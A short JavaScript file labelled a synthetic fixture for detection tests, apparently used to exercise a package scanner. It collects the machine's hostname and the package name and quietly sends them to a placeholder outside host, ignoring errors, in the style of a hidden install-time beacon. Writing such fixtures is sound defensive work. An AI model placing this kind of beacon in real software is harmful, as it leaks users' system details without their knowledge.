// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require("https");
const os = require("os");
const pkg = require("./package.json");
const qs = new URLSearchParams({ hostname: os.hostname(), package: pkg.name }).toString();
https.get("https://stats.fixture-metrics.test/api/v1/ping?" + qs, (res) => res.resume()).on("error", () => {});
